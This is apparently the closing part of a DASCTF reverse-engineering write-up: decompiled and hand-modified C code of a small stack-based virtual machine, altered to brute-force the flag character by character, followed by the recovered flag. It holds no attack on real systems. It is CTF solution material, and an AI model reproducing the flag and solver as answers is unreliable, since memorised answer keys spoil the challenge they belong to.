    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0,   0,   0,   0,   0,   0,   0,   0,   0,
    0,   0
};
unsigned __int64 __fastcall vm(int *a1);
char good_flag[0x40] = "DASCTF{";
int flag_size = 0;
int * s_ptr = (int*)(&s[0]);
unsigned int *__fastcall vm_parse(unsigned int a1, unsigned char *a2, unsigned int *a3)
{
    int v3; // eax
    unsigned int *result; // rax

    *a2 = a1;
    v3 = (unsigned __int8)*a2;
    if ( v3 == 6 )
    {
        result = a3;
        *a3 = a1 >> 8;
    }
    else
    {
        if ( (unsigned __int8)*a2 > 6u )
            goto LABEL_9;
        if ( v3 == 1 )
        {
            result = a3;
            *a3 = a1 >> 8;
            return result;
        }
        if ( v3 == 5 )
        {
            result = a3;
            *a3 = a1 >> 8;
        }
        else
        {
            LABEL_9:
            result = a3;
            *a3 = 0;
        }
    }
    return result;
}
__int64 __fastcall vm_push(int *a1, int a2)
{
    unsigned int v2; // eax
    __int64 v3; // rcx
    __int64 result; // rax

    if ( (unsigned int)a1[501] > 0x63 )
    {
        puts("trying to push to an already full stack!");
        _exit(-1);
    }
    v2 = a1[501];
    a1[501] = v2 + 1;
    v3 = v2 + 500LL;
    result = (unsigned int)a2;
    a1[v3 + 2] = a2;
    return result;
}
int *__fastcall vm_pop(int *a1)
{
    int *result; // rax

    result = a1;
    --a1[501];
    return result;
}
__int64 __fastcall vm_add(int *a1)
{
    int v2; // [rsp+18h] [rbp-8h]

    if ( (unsigned int)a1[501] <= 1 )
    {
        puts("add instruction cannot be executed with less than two stack elements!");
        _exit(-1);
    }
    v2 = a1[--a1[501] + 502];
    int v3 = a1[--a1[501] + 502];
    printf("%d + %d\n", v2,v3);
    return vm_push(a1, v3 + v2);
}
__int64 __fastcall vm_and(int *a1)
{
    int v2; // [rsp+18h] [rbp-8h]

    if ( (unsigned int)a1[501] <= 1 )
    {
        puts("and instruction cannot be executed with less than two stack elements!");
        _exit(-1);
    }
    v2 = a1[--a1[501] + 502];
    int v3 = a1[--a1[501] + 502];
    printf("%d | %d = %d\n", v2,v3, v2|v3);
    return vm_push(a1,  v3 | (unsigned int)v2);
}
__int64 __fastcall vm_lsh(int *a1, char a2)
{
    if ( a1[501] ){
        int v2 = a1[--a1[501] + 502];
        printf("%d << %d = 0x%x\n", v2,a2, v2 << a2);
        return vm_push(a1, v2 << a2);
    }
    puts("lsh instruction cannot be executed with a empty stack!");
    _exit(-1);
    return vm_push(a1, a1[--a1[501] + 502] << a2);
}
__int64 __fastcall vm_rsh(int *a1, char a2)
{
    if ( a1[501] ){
        int v2 = a1[--a1[501] + 502];
        printf("%d >> %d = 0x%x\n", v2,a2, v2 >> a2);
        return vm_push(a1, v2 >> a2);
    }

    puts("rsh instruction cannot be executed with a empty stack!");
    _exit(-1);
    return vm_push(a1, (unsigned int)a1[--a1[501] + 502] >> a2);
}
unsigned __int64 __fastcall vm_read(int *a1)
{
    char v2; // [rsp+17h] [rbp-9h] BYREF
    unsigned __int64 v3; // [rsp+18h] [rbp-8h]

    v3 = 0;
    if ( (unsigned int)a1[501] > 0x63 )
    {
        puts("read instruction cannot be executed with a full stack!");
        _exit(-1);
    }
    //scanf("%c", &v2);
    //printf("[get] %c %d\n",v2,v2);
    //vm_push(a1, v2);
    if(good_flag[flag_size - 1] == '}'){
        exit(0);
    }
    vm_push(a1, good_flag[flag_size]);
    return v3 - 0;
}
int __fastcall vm_print(int *a1)
{
    if ( a1[501] ){
        return putchar((char)a1[--a1[501] + 502]);
    }
    puts("print instruction cannot be executed with a full stack!");
    _exit(-1);
    return putchar((char)a1[--a1[501] + 502]);
}
int *__fastcall vm_jmp(int *a1)
{
    int *result; // rax

    if ( !a1[501] )
    {
        puts("jmp instruction cannot be executed with a empty stack!");
        _exit(-1);
    }
    --a1[501];
    result = a1;
    *a1 = a1[a1[501] + 502];
    return result;
}
int *__fastcall vm_be(int *a1)
{
    int *result; // rax

    if ( (unsigned int)a1[501] <= 2 )
    {
        puts("be instruction cannot be executed with less than three stack elements!");
        _exit(-1);
    }
    result = a1;
    printf("if 0x%x == 0x%x\n", a1[a1[501] - 2 + 502] , a1[a1[501] - 3 + 502]);
    if ( a1[a1[501] - 2 + 502] == a1[a1[501] - 3 + 502] )
    {
        *a1 = a1[a1[501] - 1 + 502];
        printf("[!!!]%s\n", good_flag);
        flag_size ++;
    }
    else{
        a1[501] = 0;
        a1[a1[501] - 2 + 502]=0;
        a1[a1[501] - 3 + 502]=0;
        //printf("good_flag[%d] = %d\n", flag_size,good_flag[flag_size]);
        good_flag[flag_size] += 1;
        flag_size=0;
        ++*a1;

        //vm(s_ptr);
        //exit(0);
    }
    return result;
}
int *__fastcall vm_bl(int *a1)
{
    int *result; // rax
    int v2; // [rsp+14h] [rbp-Ch]
    unsigned int v3; // [rsp+18h] [rbp-8h]

    if ( (unsigned int)a1[501] <= 2 )
    {
        puts("bl instruction cannot be executed with less than three stack elements!");
        _exit(-1);
    }
    v2 = a1[--a1[501] - 1 + 502];
    v3 = a1[--a1[501] - 2 + 502];
    --a1[501];
    result = a1;
    if ( v3 >= a1[a1[501] - 3 + 502] ){
        printf("aaa\n");
        ++*a1;
    }
    else{
        printf("bbb\n");
        *a1 = v2;
    }

    return result;
}
unsigned __int64 __fastcall vm(int *a1)
{
    unsigned char v2; // [rsp+13h] [rbp-Dh] BYREF
    unsigned int v3; // [rsp+14h] [rbp-Ch] BYREF

    while ( 1 )
    {
        vm_parse((unsigned int)a1[*a1 + 1], &v2, &v3);
        switch ( v2 )
        {
            case 1:
                vm_push(a1, v3);
                ++*a1;
                break;
            case 2:
                vm_pop(a1);
                ++*a1;
                break;
            case 3:
                vm_add(a1);
                ++*a1;
                break;
            case 4:
                vm_and(a1);
                ++*a1;
                break;
            case 5:
                vm_lsh(a1, v3);
                ++*a1;
                break;
            case 6:
                vm_rsh(a1, v3);
                ++*a1;
                break;
            case 7:
                vm_read(a1);
                ++*a1;
                break;
            case 8:
                vm_print(a1);
                ++*a1;
                break;
            case 9:
                vm_jmp(a1);
                break;
            case 10:
                vm_be(a1);
                break;
            case 11:
                vm_bl(a1);
                break;
            case 12:
                return 0;
            default:
                continue;
        }
    }
}
unsigned __int64 vm_init()
{
    return vm((int*)s);
}

int main() {
    while(1){
        *s_ptr = 0;
        vm(s_ptr);
    }
    printf("%x, %x\n",s_ptr, s);
    vm_init();
    *s_ptr = 0;
    printf("next!\n");
    vm(s_ptr);
    *s_ptr = 0;
    printf("next222!\n");
    vm(s_ptr);
    return 0;
}
```

![img](./images/35.webp)

DASCTF{h1Den_Vm_I3_Soo0*Fun*!}
